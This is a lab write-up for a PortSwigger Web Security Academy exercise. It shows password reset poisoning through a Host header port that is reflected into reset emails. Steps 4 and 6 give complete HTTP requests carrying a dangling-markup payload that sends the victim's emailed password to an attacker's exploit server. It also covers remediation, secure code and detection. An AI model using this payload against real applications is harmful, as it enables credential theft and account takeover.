# Lab: Password reset poisoning via dangling markup

A PortSwigger Web Security Academy lab in which the `Host` header cannot be replaced outright, but an arbitrary **port** can be appended — and that port is reflected unescaped inside a single-quoted HTML attribute in the password-reset email, giving a dangling-markup primitive that exfiltrates the victim's new password to an attacker-controlled server.

> [!warning] Authorized use only
> This technique steals another user's credentials out of an email body. Practise it on the PortSwigger lab or your own infrastructure. Never run it against a live mail flow you are not authorized to test.

---

## Reference

- PortSwigger Lab:
  [https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-password-reset-poisoning-via-dangling-markup](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-password-reset-poisoning-via-dangling-markup)

- Background theory — Password reset poisoning:
  [https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning)

---

## Lab Credentials

- **Victim user:** `carlos`
- **Attacker user:** `wiener` / `peter`
- **Attacker infrastructure:** the lab's exploit server, which provides both an **email client** (for reading mail sent to `wiener`) and an **access log** (for receiving the exfiltrated data)

---

## Objective

Log in to Carlos's account. There is no reset token to steal — the application emails the **new password directly in the body text** — so the goal is to read the body of an email you never receive.

---

## Vulnerability Overview

This lab differs from [[Basic-Password-Reset-Poisoning]] in three important ways, and each one shapes the attack:

| | Basic password reset poisoning | This lab |
| --- | --- | --- |
| What the email contains | A reset **link with a token** | A generic login link and the **new password in plain text** |
| Host header handling | The domain can be replaced wholesale | Replacing the domain causes a **server error**; only a port can be added |
| How data is stolen | Victim clicks the poisoned link, token lands in your logs | Nothing is clicked — **dangling markup** drags the rest of the email body into a URL |

The chain has two independent weaknesses:

1. **Loose `Host` validation.** The application validates the hostname but not the port component. An arbitrary, **non-numeric** port such as `:arbitraryport` is accepted, the request still routes to the site, and the reset email is still generated.
2. **Unescaped reflection into a quoted attribute.** That port value is written into a link in the email's HTML as part of an **unescaped, single-quoted string**, and the new password appears *later* in the same document.

Weakness 2 alone would be inert without weakness 1 supplying an injection point, and weakness 1 alone would be harmless if the value were escaped.

### Why dangling markup and not `<script>`

The email client renders mail through **DOMPurify**, so an injected `<script>` or event handler is stripped before it executes. But the client also offers a **"view raw HTML"** mode, and that view is not sanitized at all — which is how you *observe* the injection during recon.

Dangling markup sidesteps the sanitizer question entirely. Instead of executing code, you open an HTML construct and never close it. Everything that follows in the document is swallowed into the unterminated attribute and then transmitted as part of a URL when the client resolves it. No script executes, so no script filter applies.

> [!note] Real-world relevance
> The lab hint — *"some antivirus software scans links in emails to identify whether they are malicious"* — is the point of the whole technique. The victim does not have to click anything. A mail security product, link-rewriting gateway, or preview generator that fetches the URL on the victim's behalf will complete the exfiltration for you.

---

## Root Cause

- The application builds absolute URLs in the reset email from the client-supplied `Host` header.
- Validation checks the **hostname** but ignores the **port**, so the header remains partially attacker-controlled.
- The resulting value is interpolated into HTML **without attribute-context escaping** — a single quote in the input terminates the attribute.
- The reset email transports a **live credential** in its body rather than a single-use, short-lived token, so anything that reads the body achieves full account takeover.

---

## Exploitation Steps

### Step 1 — Baseline the reset flow with your own account

Request a password reset for `wiener`, then read the mail in the exploit server's email client. Note what is *not* there:

- The link points at the generic login page.
- There is **no** `?token=` parameter in the URL.
- The **new password is printed in the email body**.

That last point is what makes exfiltration, rather than token theft, the objective.

### Step 2 — Confirm the sanitizer boundary

In the proxy history, look at the response to:

```http
GET /email HTTP/1.1
```

The email's HTML is assembled into a string and then passed through **DOMPurify** before the browser renders it. In the email client UI, switch to the **raw HTML** view of the same message — that view is unsanitized, and it is where you will read back your injected payload during the next step.

### Step 3 — Probe how much of the Host header you control

Send `POST /forgot-password` to Repeater and try replacing the domain outright:

```http
POST /forgot-password HTTP/1.1
Host: attacker.example.net
Content-Type: application/x-www-form-urlencoded

csrf=YOUR-CSRF-TOKEN&username=wiener
```

This returns a **server error** — the hostname is validated. Now append an arbitrary, non-numeric port to the legitimate host instead:

```http
POST /forgot-password HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net:arbitraryport
Content-Type: application/x-www-form-urlencoded

csrf=YOUR-CSRF-TOKEN&username=wiener
```

The request reaches the site normally **and still triggers a reset email**. Check the raw HTML of that email: the string `arbitraryport` appears inside a link, within an unescaped single-quoted string, with the new password further down the document.

That is the whole vulnerability. The port is the injection point.

### Step 4 — Break out of the string with a dangling-markup payload

Replace the port with a payload that closes the existing single-quoted string and opens an anchor whose `href` is left deliberately unterminated:

```http
POST /forgot-password HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net:'<a href="//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/?
Content-Type: application/x-www-form-urlencoded

csrf=YOUR-CSRF-TOKEN&username=wiener
```

Reading the payload piece by piece:

| Fragment | Effect |
| --- | --- |
| `'` | Terminates the single-quoted string the port is reflected into |
| `<a href="` | Starts a new anchor and opens a double-quoted `href` |
| `//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/?` | Protocol-relative URL to your server, ending in `?` so what follows becomes the query string |
| *(no closing `"` or `>`)* | The attribute **dangles** — every subsequent byte of the email, including the new password, is consumed as part of the URL until the parser meets the next `"` |

### Step 5 — Collect the leaked body

Check the email client. The message now looks broken — most of its content has vanished, because it was absorbed into the unterminated attribute rather than rendered.

Then check the exploit server **access log**. There is an entry beginning:

```text
GET /?/login'>[…]
```

The remainder of that request line is the rest of the email body, including the new password.

### Step 6 — Repeat against the victim

Send the same request one final time with the username swapped:

```http
POST /forgot-password HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net:'<a href="//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/?
Content-Type: application/x-www-form-urlencoded

csrf=YOUR-CSRF-TOKEN&username=carlos
```

Refresh the access log, read Carlos's new password out of the corresponding entry, and log in as `carlos` to solve the lab.

---

## Impact

| Dimension | Outcome |
| --- | --- |
| Confidentiality | Full disclosure of the victim's newly issued password, plus any other content in the reset email |
| Integrity | Complete account takeover; the attacker can change credentials, recovery address, and MFA settings |
| Availability | The victim is locked out — their old password no longer works, and the new one is attacker-known |
| Scope | Any account whose username or email the attacker can guess; trivially scriptable across a user list |
| Detectability | Very low from the victim's side — no phishing page, no link to click, no visible redirect |
| Prerequisites | None beyond network access to the reset endpoint; **no victim interaction is required** |

The password never traverses an attacker-controlled *page*, only an attacker-controlled *URL fetch*, which is why link-scanning security products can complete the attack unaided.

---

## Remediation

1. **Never derive URLs from the request.** Build absolute URLs in email templates from a hardcoded canonical origin held in server configuration, not from the `Host` header.
2. **Validate the entire authority, not just the hostname.** Compare the full `host:port` against an allowlist and reject anything else with a 400 at the edge, before the request reaches application code.
3. **Reject non-numeric ports outright.** A port is digits only; anything else is an attack, not a typo.
4. **Escape by output context.** A value placed inside an HTML attribute must be attribute-escaped so `'`, `"`, `<` and `>` cannot terminate it. Use the templating engine's context-aware escaper rather than a generic string filter.
5. **Do not email credentials.** Send a single-use, short-lived, high-entropy reset **token** bound to the account, and require the user to choose their own password. A leaked token that expires in fifteen minutes is far less valuable than a leaked password.
6. **Sanitize the raw view too.** If a client offers a "view source" mode for untrusted HTML, it must render that source as escaped text, never as markup.
7. **Set a restrictive `Content-Security-Policy`** on any page that renders untrusted HTML, so unterminated attributes cannot reach an external origin. See [[Content-Security-Policy-Bypass]] for how weak policies fail.

---

## Secure Example

Canonical origin from configuration, numeric-only port validation, and a token instead of a password:

```php
<?php
// Canonical origin — never derived from $_SERVER['HTTP_HOST'].
const APP_ORIGIN = 'https://accounts.example.com';

// Edge/bootstrap check: reject any request whose authority is not on the allowlist.
$allowedAuthorities = ['accounts.example.com', 'accounts.example.com:443'];
if (!in_array($_SERVER['HTTP_HOST'] ?? '', $allowedAuthorities, true)) {
    http_response_code(400);
    exit('Bad Request');
}

// Single-use, short-lived token; the password itself is never emailed.
$token = bin2hex(random_bytes(32));
store_reset_token($userId, hash('sha256', $token), time() + 900); // 15 minutes

$resetUrl = APP_ORIGIN . '/reset?token=' . rawurlencode($token);

// Attribute-context escaping so a quote cannot terminate the attribute.
$safeUrl = htmlspecialchars($resetUrl, ENT_QUOTES | ENT_HTML5, 'UTF-8');
$body = '<a href="' . $safeUrl . '">Reset your password</a>';
```

The equivalent hardening at the edge, so malformed authorities never reach PHP at all:

```nginx
server {
    listen 443 ssl;
    server_name accounts.example.com;

    # Any request whose Host is not exactly the canonical name is refused.
    if ($host != "accounts.example.com") {
        return 400;
    }
}
```

---

## Detection & Blue-Team

- **Alert on non-numeric ports in `Host`.** A regex as simple as `:[^0-9]` against the header value catches the probe stage of this exact attack, and has essentially no false positives.
- **Alert on HTML metacharacters in `Host`** — `'`, `"`, `<`, `>`, or whitespace in a `Host` header is never legitimate traffic.
- **Log the `Host` value with every outbound email.** Any reset mail generated from a request whose authority is not the canonical origin is, by definition, a poisoned reset.
- **Watch for truncated outbound mail.** A successful dangling-markup injection produces emails whose rendered body is conspicuously short or empty; a template that suddenly renders 200 bytes instead of 2 KB is a strong signal.
- **Monitor mail-gateway link fetches to unknown origins.** If the link scanner is issuing requests to a domain that has never appeared in your templates, it is being used as the exfiltration channel.
- **Rate-limit and alert on the reset endpoint per source IP and per target username** — the final step of this attack requires reissuing the reset for the victim, which is a distinctive pattern.

---

## Key Takeaway

> Validating the hostname but not the port leaves the `Host` header attacker-controlled. And when a token-less reset design puts the credential itself in the email body, an injection that merely *reads* the document is enough for full account takeover — no script execution, and no victim click, required.

## References

- [PortSwigger Web Security Academy — HTTP Host header attacks](https://portswigger.net/web-security/host-header)
- [PortSwigger Research — Practical HTTP Host header attacks](https://portswigger.net/research/practical-http-host-header-attacks)
- [RFC 9110 §7.2 — Host and `:authority`](https://www.rfc-editor.org/rfc/rfc9110.html#name-host-and-authority)
- [RFC 7239 — Forwarded HTTP Extension](https://www.rfc-editor.org/rfc/rfc7239.html)
- [CWE-644 — Improper Neutralization of HTTP Headers for Scripting Syntax](https://cwe.mitre.org/data/definitions/644.html)
- [PortSwigger Web Security Academy — Dangling markup injection](https://portswigger.net/web-security/cross-site-scripting/dangling-markup)
- [OWASP Cheat Sheet — Forgot Password](https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html)
- [CWE-640 — Weak Password Recovery Mechanism for Forgotten Password](https://cwe.mitre.org/data/definitions/640.html)

---

## Related
- [[Basic-Password-Reset-Poisoning]] — the base technique; this lab is its constrained, token-less variant.
- [[Password-Reset-Poisoning]] — the general vulnerability class and its variations.
- [[HTTP-Host-Header-Attacks]] — parent note on why the `Host` header is trusted and how that breaks.
- [[Host-Header-Authentication-Bypass]] — a different consequence of the same loose host validation.
- [[HTML-Injection-Vulnerability]] — the injection primitive dangling markup belongs to.
- [[Html-Injection-Payload]] — payload collection including markup-breakout constructs.
- [[Content-Security-Policy-Bypass]] — why CSP is the control that stops dangling-markup exfiltration, and how it is evaded.
- [[Cross-Site-Scripting(XSS)]] — the sanitizer-dependent alternative that DOMPurify blocks here.
- [[hostinject]] — automates the discovery of host-header reflections like this one.
